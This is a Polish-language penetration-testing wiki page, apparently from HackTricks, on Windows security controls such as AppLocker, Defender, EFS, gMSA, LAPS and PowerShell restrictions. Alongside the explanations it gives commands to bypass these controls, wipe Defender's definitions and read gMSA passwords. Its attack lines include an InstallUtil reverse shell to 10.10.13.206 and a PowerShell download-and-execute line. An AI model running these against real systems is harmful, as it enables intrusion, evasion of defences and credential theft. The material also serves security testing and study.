# <span class="translation-source-anchor" id="windows-security-controls"></span>Mechanizmy zabezpieczeń systemu Windows

{{#include ../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="applocker-policy"></span>Zasady AppLocker

Biała lista aplikacji to lista zatwierdzonych aplikacji lub plików wykonywalnych, które mogą znajdować się w systemie i być w nim uruchamiane. Jej celem jest ochrona środowiska przed szkodliwym złośliwym oprogramowaniem i niezatwierdzonymi programami, które nie odpowiadają konkretnym potrzebom biznesowym organizacji.

[AppLocker](https://docs.microsoft.com/en-us/windows/security/threat-protection/windows-defender-application-control/applocker/what-is-applocker) to **rozwiązanie firmy Microsoft do tworzenia białych list aplikacji** , które zapewnia administratorom systemu kontrolę nad tym, **które aplikacje i pliki mogą uruchamiać użytkownicy**. Zapewnia **szczegółową kontrolę** nad plikami wykonywalnymi, skryptami, plikami instalatora Windows, bibliotekami DLL, aplikacjami pakietowymi i instalatorami aplikacji pakietowych.\
Organizacje często **blokują cmd.exe i PowerShell.exe** oraz zabraniają zapisu w niektórych katalogach, **ale to wszystko można obejść**.

### <span class="translation-source-anchor" id="check"></span>Kontrola

Sprawdź, które pliki i rozszerzenia są na czarnej/białej liście:

```bash
Get-ApplockerPolicy -Effective -xml

Get-AppLockerPolicy -Effective | select -ExpandProperty RuleCollections

$a = Get-ApplockerPolicy -effective
$a.rulecollections
```

`Test-AppLockerPolicy` sprawdza pliki kandydujące dla określonej tożsamości w odniesieniu do zasad AppLocker. Przetestuj konto, którego token będzie używany do uruchomienia ładunku, ponieważ reguły mogą dotyczyć użytkowników lub grup; przydatne jest też polecenie `Get-AppLockerFileInformation`, które pozwala sprawdzić ścieżkę, skrót i metadane wydawcy, na podstawie których mogą być dopasowywane reguły.<sup>[[5]](#references)</sup>

```powershell
$policy = Get-AppLockerPolicy -Effective
$user = [System.Security.Principal.WindowsIdentity]::GetCurrent().Name
Test-AppLockerPolicy -PolicyObject $policy -Path C:\Users\Public\payload.exe -User $user
Get-AppLockerFileInformation -Path C:\Users\Public\payload.exe | Format-List
```

Zanim uznasz odmowny wynik testu za skuteczną blokadę, sprawdź **obowiązujący tryb wymuszania dla tej kolekcji reguł** oraz usługę Tożsamość aplikacji. Tryb `AuditOnly` ocenia reguły, ale nadal zezwala na uruchomienie, natomiast `NotConfigured` nie oznacza tego samego co wyłączenie, jeśli dana kolekcja zawiera reguły.<sup>[[7]](#references)</sup> Zatrzymana usługa `AppIDSvc` uniemożliwia wymuszanie zasad AppLocker.<sup>[[9]](#references)</sup> Te kontrole pozwalają odróżnić rzeczywiste obejście od sytuacji, w której zasady nigdy nie blokowały pliku. rzeczywiste obejście od sytuacji, w której zasady nigdy nie blokowały pliku.

```powershell
(Get-AppLockerPolicy -Effective).RuleCollections | Select-Object CollectionType, EnforcementMode
Get-Service AppIDSvc
Get-AppLockerFileInformation -EventLog -EventType Audited -Statistics
```

W kontrolowanym teście uruchomienia sprawdź dziennik zdarzeń AppLocker: **8003/8006** oznaczają, że plik EXE/DLL lub skrypt/MSI zostałby zablokowany w trybie inspekcji; **8004/8007** oznaczają, że został faktycznie zablokowany. Testuj ten sam typ pliku i tę samą tożsamość, które będą używane w planowanej ścieżce uruchomienia.<sup>[[8]](#references)</sup>

Ta ścieżka rejestru zawiera konfiguracje i zasady stosowane przez AppLocker, dzięki czemu można sprawdzić bieżący zestaw reguł wymuszanych w systemie:

- `HKLM\Software\Policies\Microsoft\Windows\SrpV2`

### <span class="translation-source-anchor" id="bypass"></span>Obejście

- Przydatne **zapisywalne foldery** do obejścia zasad AppLocker: jeśli AppLocker zezwala na uruchamianie dowolnych plików w `C:\Windows\System32` lub `C:\Windows`, istnieją **zapisywalne foldery** , których można użyć, aby **obejść te zasady**.

```
C:\Windows\System32\Microsoft\Crypto\RSA\MachineKeys
C:\Windows\System32\spool\drivers\color
C:\Windows\Tasks
C:\windows\tracing
```

- Często **zaufane** pliki binarne [**„LOLBAS”**](https://lolbas-project.github.io/) również mogą pomóc w obejściu AppLocker.
- **Źle napisane reguły również można obejść**
  - Na przykład **`<FilePathCondition Path="%OSDRIVE%*\allowed*"/>`** można utworzyć w dowolnym miejscu **folder o nazwie `allowed`** , a zostanie on dopuszczony.
  - Organizacje często skupiają się również na **blokowaniu pliku wykonywalnego `%System32%\WindowsPowerShell\v1.0\powershell.exe`**, ale zapominają o **innych** [**lokalizacjach plików wykonywalnych PowerShell**](https://www.powershelladmin.com/wiki/PowerShell_Executables_File_System_Locations), takich jak `%SystemRoot%\SysWOW64\WindowsPowerShell\v1.0\powershell.exe` lub `PowerShell_ISE.exe`.
- **Wymuszanie reguł dla bibliotek DLL jest bardzo rzadko włączane** ze względu na dodatkowe obciążenie systemu i konieczność przeprowadzenia testów, aby upewnić się, że nic nie przestanie działać. Wykorzystanie **bibliotek DLL jako tylnych furtek pomoże więc obejść AppLocker**.
- Możesz użyć [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) lub [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), aby **wykonywać kod Powershell** w dowolnym procesie i ominąć AppLocker. Więcej informacji: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="credentials-storage"></span>Przechowywanie poświadczeń

### <span class="translation-source-anchor" id="security-accounts-manager-sam"></span>Menedżer kont zabezpieczeń (SAM)

Poświadczenia lokalne znajdują się w tym pliku; hasła są zahaszowane.

### <span class="translation-source-anchor" id="local-security-authority-lsa---lsass"></span>Lokalny urząd zabezpieczeń (LSA) — LSASS

**Poświadczenia** (w postaci skrótów) są **zapisywane** w **pamięci** tego podsystemu, aby umożliwić jednokrotne logowanie.\
**LSA** zarządza lokalnymi **zasadami zabezpieczeń** (zasadami haseł, uprawnieniami użytkowników...), **uwierzytelnianiem**, **tokenami dostępu**...\
LSA będzie **weryfikować** podane poświadczenia w pliku **SAM** (przy logowaniu lokalnym) oraz **komunikować się** z **kontrolerem domeny** , aby uwierzytelnić użytkownika domeny.

**Poświadczenia** są **zapisywane** w **procesie LSASS**: bilety Kerberos, skróty NT i LM oraz łatwe do odszyfrowania hasła.

### <span class="translation-source-anchor" id="lsa-secrets"></span>Sekrety LSA

LSA może zapisywać na dysku niektóre poświadczenia:

- Hasło konta komputera w usłudze Active Directory (niedostępny kontroler domeny).
- Hasła kont usług systemu Windows
- Hasła zadań zaplanowanych
- Inne (hasła aplikacji IIS...)

### NTDS.dit

Jest to baza danych usługi Active Directory. Występuje wyłącznie na kontrolerach domeny.

## Defender

[**Microsoft Defender**](https://en.wikipedia.org/wiki/Microsoft_Defender) to program antywirusowy dostępny w systemach Windows 10 i Windows 11 oraz w wersjach systemu Windows Server. **Blokuje** popularne narzędzia do testów penetracyjnych, takie jak **`WinPEAS`**. Istnieją jednak sposoby na **ominięcie tych zabezpieczeń**.

### <span class="translation-source-anchor" id="check-1"></span>Kontrola

Aby sprawdzić **stan** **Defendera** , możesz wykonać polecenie cmdlet PS **`Get-MpComputerStatus`** (sprawdź wartość **`RealTimeProtectionEnabled`** , aby dowiedzieć się, czy ochrona jest aktywna):

<pre class="language-powershell"><code class="lang-powershell">PS C:\> Get-MpComputerStatus

[...]
AntispywareEnabled              : True
AntispywareSignatureAge         : 1
AntispywareSignatureLastUpdated : 12/6/2021 10:14:23 AM
AntispywareSignatureVersion     : 1.323.392.0
AntivirusEnabled                : True
[...]
NISEnabled                      : False
NISEngineVersion                : 0.0.0.0
[...]
<strong>RealTimeProtectionEnabled       : True
</strong>RealTimeScanDirection           : 0
PSComputerName                  :
</code></pre>

Aby wyświetlić informacje o nim, możesz też uruchomić:

```bash
WMIC /Node:localhost /Namespace:\\root\SecurityCenter2 Path AntiVirusProduct Get displayName /Format:List
wmic /namespace:\\root\securitycenter2 path antivirusproduct
sc query windefend

#Delete all rules of Defender (useful for machines without internet access)
"C:\Program Files\Windows Defender\MpCmdRun.exe" -RemoveDefinitions -All
```

## <span class="translation-source-anchor" id="encrypted-file-system-efs"></span>Szyfrowanie systemu plików (EFS)

EFS zabezpiecza pliki za pomocą szyfrowania, wykorzystując **klucz symetryczny** znany jako **klucz szyfrowania pliku (FEK)**. Ten klucz jest szyfrowany **kluczem publicznym** użytkownika i przechowywany w metadanych NTFS `$EFS` pliku (`$LOGGED_UTILITY_STREAM`), **a nie** w zwykłym alternatywnym strumieniu danych `$DATA`.<sup>[[10]](#references)</sup> Gdy konieczne jest odszyfrowanie, odpowiadający mu **klucz prywatny** z certyfikatu cyfrowego użytkownika odszyfrowuje FEK. Skonfigurowany agent odzyskiwania danych (DRA) ma oddzielną, zaszyfrowaną kopię FEK w polu odzyskiwania danych.<sup>[[13]](#references)</sup>

**Scenariusze odszyfrowywania bez udziału użytkownika** obejmują:

- Pliki lub foldery przenoszone do systemu plików bez obsługi EFS, takiego jak [FAT32](https://en.wikipedia.org/wiki/File_Allocation_Table), są automatycznie odszyfrowywane.
- Zaszyfrowane pliki wysyłane przez sieć za pomocą protokołu SMB/CIFS są odszyfrowywane przed transmisją.

Ta metoda szyfrowania zapewnia właścicielowi **przezroczysty dostęp** do zaszyfrowanych plików. Samo zmienienie hasła właściciela i zalogowanie się nie umożliwi jednak ich odszyfrowania.

**Najważniejsze informacje**:

- EFS wykorzystuje symetryczny klucz FEK, szyfrowany kluczem publicznym użytkownika.
- Do odszyfrowania używany jest klucz prywatny użytkownika, aby uzyskać dostęp do FEK.
- Automatyczne odszyfrowywanie następuje w określonych sytuacjach, na przykład podczas kopiowania do systemu FAT32 lub transmisji przez sieć.
- Właściciel może uzyskać dostęp do zaszyfrowanych plików bez dodatkowych czynności.

### <span class="translation-source-anchor" id="check-efs-info"></span>Sprawdzanie informacji EFS

Nie wyciągaj wniosków o użyciu EFS na podstawie `%APPDATA%\Microsoft\Protect`: przechowuje on główne klucze DPAPI używane przez wiele funkcji systemu Windows.<sup>[[19]](#references)</sup> Zamiast tego sprawdź zaszyfrowany plik za pomocą polecenia `cipher /c "C:\path\file"`, aby wyświetlić certyfikaty użytkownika i odzyskiwania. Polecenia `cipher /e` i `cipher /d` szyfrują i odszyfrowują pliki dla podmiotu, który ma odpowiedni klucz prywatny.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="decrypting-efs-files"></span>Odszyfrowywanie plików EFS

Jeśli polecenie `cipher /c` wyświetla certyfikat odzyskiwania, a Ty masz jego **odpowiadający mu klucz prywatny DRA** w pliku PFX, zaimportuj ten plik PFX do magazynu certyfikatów bieżącego użytkownika, a następnie odszyfruj plik.<sup>[[11]](#references)[[12]](#references)</sup> Nowo wygenerowany certyfikat DRA nie może odszyfrować starszych plików: jego klucz publiczny musiał być dołączony już w chwili szyfrowania pliku. Dostęp na podstawie listy ACL systemu NTFS ani samo zresetowanie hasła konta nie zapewniają wymaganego klucza prywatnego.<sup>[[13]](#references)</sup>

```cmd
cipher /c "C:\path\file"
certutil -user -importPFX My recovery.pfx
cipher /d "C:\path\file"
```

#### <span class="translation-source-anchor" id="being-authority-system"></span>Uzyskanie uprawnień SYSTEM

To podejście wymaga, aby **użytkownik będący ofiarą** **uruchomił** **proces** na hoście. Jeśli tak, w sesji `meterpreter` możesz podszyć się pod token procesu użytkownika (`impersonate_token` z `incognito`). Możesz też `migrate` do procesu użytkownika.

#### <span class="translation-source-anchor" id="knowing-the-users-password"></span>Znajomość hasła użytkownika

Mimikatz może zaimportować certyfikat i klucz prywatny użytkownika, a następnie użyć ich do odszyfrowania plików chronionych przez EFS.<sup>[[2]](#references)</sup>

{{#ref}}
https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files
{{#endref}}

## <span class="translation-source-anchor" id="group-managed-service-accounts-gmsa"></span>Konta usług zarządzane przez grupę (gMSA)

Firma Microsoft opracowała **konta usług zarządzane przez grupę (gMSA)** , aby uprościć zarządzanie kontami usług w infrastrukturach IT. W przeciwieństwie do tradycyjnych kont usług, w przypadku których często włączone jest ustawienie „**Hasło nigdy nie wygasa**”, gMSA oferują bezpieczniejsze i łatwiejsze w zarządzaniu rozwiązanie:

- **Automatyczne zarządzanie hasłami**: gMSA używają złożonego hasła o długości 240 bajtów, które jest zazwyczaj zmieniane co 30 dni. Kontrolery domeny wyprowadzają je z materiału klucza KDS, eliminując konieczność ręcznej aktualizacji hasła.<sup>[[16]](#references)[[20]](#references)</sup>
- **Zwiększone bezpieczeństwo**: tych kont nie można zablokować ani używać do logowania interaktywnego, co zwiększa ich bezpieczeństwo.
- **Obsługa wielu hostów**: gMSA można współdzielić między wieloma hostami, dzięki czemu idealnie nadają się do usług działających na wielu serwerach.
- **Obsługa zadań zaplanowanych**: w przeciwieństwie do zarządzanych kont usług, gMSA obsługują uruchamianie zadań zaplanowanych.
- **Uproszczone zarządzanie SPN**: system automatycznie aktualizuje nazwę główną usługi (SPN), gdy zmieniają się dane sAMaccount lub nazwa DNS komputera, upraszczając zarządzanie SPN.

Kontroler domeny tworzy przy odczycie atrybut LDAP _**msDS-ManagedPassword**_ na podstawie materiału hasła wyprowadzonego z KDS; wartość ta nie jest niezależnie przechowywanym hasłem. Zazwyczaj zmienia się co 30 dni.<sup>[[20]](#references)</sup> Zwracany obiekt [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e) **nie jest zaszyfrowanym hasłem**: jego pole `CurrentPassword` zawiera hasło w postaci jawnej.<sup>[[14]](#references)</sup> Dostęp jest weryfikowany na podstawie `msDS-GroupMSAMembership`, więc uprawnieniami do pobierania objęty jest każdy podmiot zabezpieczeń, któremu je przyznano, a nie tylko administratorzy lub hosty usług.<sup>[[15]](#references)</sup> Połączenie LDAP musi zapewniać poufność, na przykład za pomocą LDAPS lub szyfrowania SASL.<sup>[[20]](#references)</sup>

Informacje o wyprowadzaniu haseł w trybie offline po ujawnieniu klucza głównego KDS znajdziesz w artykule [Golden gMSA/dMSA](active-directory-methodology/golden-dmsa-gmsa.md).

![https://cube0x0.github.io/Relaying-for-gMSA/](../images/asd1.png)<sup>[[3]](#references)</sup>

Hasło można odczytać za pomocą narzędzia [**GMSAPasswordReader**](https://github.com/rvazarkar/GMSAPasswordReader)**:**

```
/GMSAPasswordReader --AccountName jkohler
```

[**Więcej informacji znajdziesz w tym wpisie**](https://cube0x0.github.io/Relaying-for-gMSA/)<sup>[[3]](#references)</sup>

Sprawdź też tę [stronę internetową](https://cube0x0.github.io/Relaying-for-gMSA/), na której opisano, jak przeprowadzić **atak przekaźnikowy NTLM** , aby **odczytać** **hasło** konta **gMSA**.<sup>[[3]](#references)</sup>

## LAPS

Podczas enumeracji rozróżniaj **starszą wersję Microsoft LAPS** od natywnej implementacji **Windows LAPS** . Windows LAPS został udostępniony w aktualizacjach systemu Windows z 11 kwietnia 2023 r. i może tworzyć kopię zapasową zarządzanego hasła lokalnego administratora w usłudze **Windows Server Active Directory** lub **Microsoft Entra ID**. Wdrożenia oparte na AD mogą dodatkowo szyfrować hasła, przechowywać historię zaszyfrowanych haseł i zarządzać hasłem trybu DSRM kontrolera domeny. Starszy instalator MSI do pobrania jest przestarzały w nowszych wersjach systemu Windows, jednak Windows LAPS może działać w trybie emulacji starszej wersji.<sup>[[6]](#references)</sup>

Ponieważ starsze Microsoft LAPS i Windows LAPS to osobne implementacje, przed zastosowaniem ataków zależnych od atrybutów lub poleceń cmdlet ustal, która z nich jest wdrożona. Podlinkowana strona opisuje wykrywanie, enumerację list ACL, pobieranie, manipulowanie terminami wygaśnięcia i odzyskiwanie offline, nie powielając tutaj tych procedur.<sup>[[6]](#references)</sup>

{{#ref}}
active-directory-methodology/laps.md
{{#endref}}

## <span class="translation-source-anchor" id="ps-constrained-language-mode"></span>Tryb języka ograniczonego w PowerShell

PowerShell [**Tryb języka ograniczonego**](https://devblogs.microsoft.com/powershell/powershell-constrained-language-mode/) **ogranicza wiele funkcji** potrzebnych do efektywnego korzystania z PowerShell, takich jak blokowanie obiektów COM, dopuszczanie wyłącznie zatwierdzonych typów .NET, przepływów pracy opartych na XAML, klas PowerShell i innych.

### <span class="translation-source-anchor" id="check-2"></span>**Sprawdź**

```bash
$ExecutionContext.SessionState.LanguageMode
#Values could be: FullLanguage or ConstrainedLanguage
```

### <span class="translation-source-anchor" id="bypass-1"></span>Obejście

`powershell.exe -Version 2` było starszą metodą obniżenia wersji, działającą tylko na hostach z zainstalowanym opcjonalnym silnikiem PowerShell 2. Nie jest już dołączany do zaktualizowanych systemów Windows 11 24H2 ani Windows Server 2025; nie traktuj go jako obecnej metody obejścia CLM.<sup>[[17]](#references)</sup> W środowisku z kontrolą aplikacji PowerShell uruchamia niezaufany kod w trybie języka ograniczonego, natomiast skrypty zaufane na podstawie zasad mogą działać w trybie pełnego języka.<sup>[[18]](#references)</sup>

W starszych konfiguracjach możesz użyć [**PSByPassCLM**](https://github.com/padovah4ck/PSByPassCLM).\
**Aby go skompilować, może być konieczne** **** _**Dodaj odwołanie**_ -> _Przeglądaj_ ->_Przeglądaj_ -> dodaj `C:\Windows\Microsoft.NET\assembly\GAC_MSIL\System.Management.Automation\v4.0_3.0.0.0\31bf3856ad364e35\System.Management.Automation.dll` i **zmień projekt na .Net4.5**.

#### <span class="translation-source-anchor" id="direct-bypass"></span>Bezpośrednie obejście:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /U c:\temp\psby.exe
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Powłoka odwrotna:

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\InstallUtil.exe /logfile= /LogToConsole=true /revshell=true /rhost=10.10.13.206 /rport=443 /U c:\temp\psby.exe
```

Możesz użyć [**ReflectivePick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick) lub [**SharpPick**](https://github.com/PowerShellEmpire/PowerTools/tree/master/PowerPick), aby **wykonywać kod PowerShell** w dowolnym procesie i ominąć tryb ograniczony. Więcej informacji: [https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="ps-execution-policy"></span>Zasady wykonywania skryptów PowerShell

Domyślnie ustawiona jest wartość **restricted.** Główne sposoby obejścia tych zasad:<sup>[[4]](#references)</sup>

```bash
1º Just copy and paste inside the interactive PS console
2º Read en Exec
Get-Content .runme.ps1 | PowerShell.exe -noprofile -
3º Read and Exec
Get-Content .runme.ps1 | Invoke-Expression
4º Use other execution policy
PowerShell.exe -ExecutionPolicy Bypass -File .runme.ps1
5º Change users execution policy
Set-Executionpolicy -Scope CurrentUser -ExecutionPolicy UnRestricted
6º Change execution policy for this session
Set-ExecutionPolicy Bypass -Scope Process
7º Download and execute:
powershell -nop -c "iex(New-Object Net.WebClient).DownloadString('http://bit.ly/1kEgbuH')"
8º Use command switch
Powershell -command "Write-Host 'My voice is my passport, verify me.'"
9º Use EncodeCommand
$command = "Write-Host 'My voice is my passport, verify me.'" $bytes = [System.Text.Encoding]::Unicode.GetBytes($command) $encodedCommand = [Convert]::ToBase64String($bytes) powershell.exe -EncodedCommand $encodedCommand
```

Więcej informacji znajdziesz [tutaj](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="security-support-provider-interface-sspi"></span>Interfejs dostawcy obsługi zabezpieczeń (SSPI)

To interfejs API, którego można używać do uwierzytelniania użytkowników.

SSPI odpowiada za znalezienie odpowiedniego protokołu dla dwóch maszyn, które chcą się komunikować. Preferowaną metodą jest Kerberos. Następnie SSPI uzgadnia, który protokół uwierzytelniania zostanie użyty. Te protokoły uwierzytelniania, nazywane dostawcami obsługi zabezpieczeń (SSP), znajdują się na każdej maszynie z systemem Windows w postaci biblioteki DLL, a obie maszyny muszą obsługiwać ten sam protokół, aby móc się komunikować.

### <span class="translation-source-anchor" id="main-ssps"></span>Główne SSP

- **Kerberos**: preferowany
  - %windir%\Windows\System32\kerberos.dll
- **NTLMv1** i **NTLMv2**: ze względu na zgodność
  - %windir%\Windows\System32\msv1_0.dll
- **Digest**: serwery WWW i LDAP, hasło w postaci skrótu MD5
  - %windir%\Windows\System32\Wdigest.dll
- **Schannel**: SSL i TLS
  - %windir%\Windows\System32\Schannel.dll
- **Negotiate**: służy do negocjowania używanego protokołu (Kerberos lub NTLM; domyślnie Kerberos)
  - %windir%\Windows\System32\lsasrv.dll

#### <span class="translation-source-anchor" id="the-negotiation-could-offer-several-methods-or-only-one"></span>Negocjacja może oferować kilka metod albo tylko jedną.

## <span class="translation-source-anchor" id="uac---user-account-control"></span>UAC — Kontrola konta użytkownika

[Kontrola konta użytkownika (UAC)](https://docs.microsoft.com/en-us/windows/security/identity-protection/user-account-control/how-user-account-control-works) to funkcja, która umożliwia **wyświetlanie monitu o zgodę na działania wymagające podwyższonych uprawnień**.

{{#ref}}
authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}




## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [Omijanie AppLocker i trybu języka ograniczonego PowerShell](https://hunter2.gitbook.io/darthsidious/defense-evasion/bypassing-applocker-and-powershell-contstrained-language-mode)
- [2] [Jak odszyfrowywać pliki EFS](https://github.com/gentilkiwi/mimikatz/wiki/howto-~-decrypt-EFS-files)
- [3] [Przekazywanie poświadczeń dla gMSA](https://cube0x0.github.io/Relaying-for-gMSA/)
- [4] [15 sposobów na obejście zasad wykonywania PowerShell](https://blog.netspi.com/15-ways-to-bypass-the-powershell-execution-policy/)
- [5] [Korzystanie z poleceń cmdlet programu Windows PowerShell dla AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/use-the-applocker-windows-powershell-cmdlets)
- [6] [Omówienie funkcji Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-overview)
- [7] [Praca z regułami AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/working-with-applocker-rules)
- [8] [Korzystanie z Podglądu zdarzeń z AppLocker](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/using-event-viewer-with-applocker)
- [9] [Procesy AppLocker i interakcje](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/app-control-for-business/applocker/applocker-processes-and-interactions)
- [10] [Strumienie plików (lokalne systemy plików)](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams)
- [11] [Polecenie Cipher](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/cipher)
- [12] [Polecenie Certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [13] [Tworzenie kopii zapasowej klucza prywatnego agenta odzyskiwania EFS](https://learn.microsoft.com/en-us/troubleshoot/windows-server/certificates-and-public-key-infrastructure-pki/back-up-recovery-agent-efs-private-key)
- [14] [MSDS-MANAGEDPASSWORD_BLOB](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/a9019740-3d73-46ef-a9ae-3ea8eb86ac2e)
- [15] [Atrybut ms-DS-GroupMSAMembership](https://learn.microsoft.com/en-us/windows/win32/adschema/a-msds-groupmsamembership)
- [16] [Zarządzane konta usług grupowych](https://learn.microsoft.com/en-us/entra/architecture/service-accounts-group-managed)
- [17] [Funkcje usunięte z systemu Windows dla klientów](https://learn.microsoft.com/en-us/windows/whats-new/removed-features)
- [18] [Zabezpieczanie programu PowerShell za pomocą funkcji App Control](https://learn.microsoft.com/en-us/powershell/scripting/security/app-control/application-control)
- [19] [Zdarzenie 4693 i klucze główne DPAPI](https://learn.microsoft.com/en-us/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-4693)
- [20] [Tworzenie msDS-ManagedPassword](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/9cd2fc5e-7305-4fb8-b233-2a60bc3eec68)
{{#include ../banners/hacktricks-training.md}}
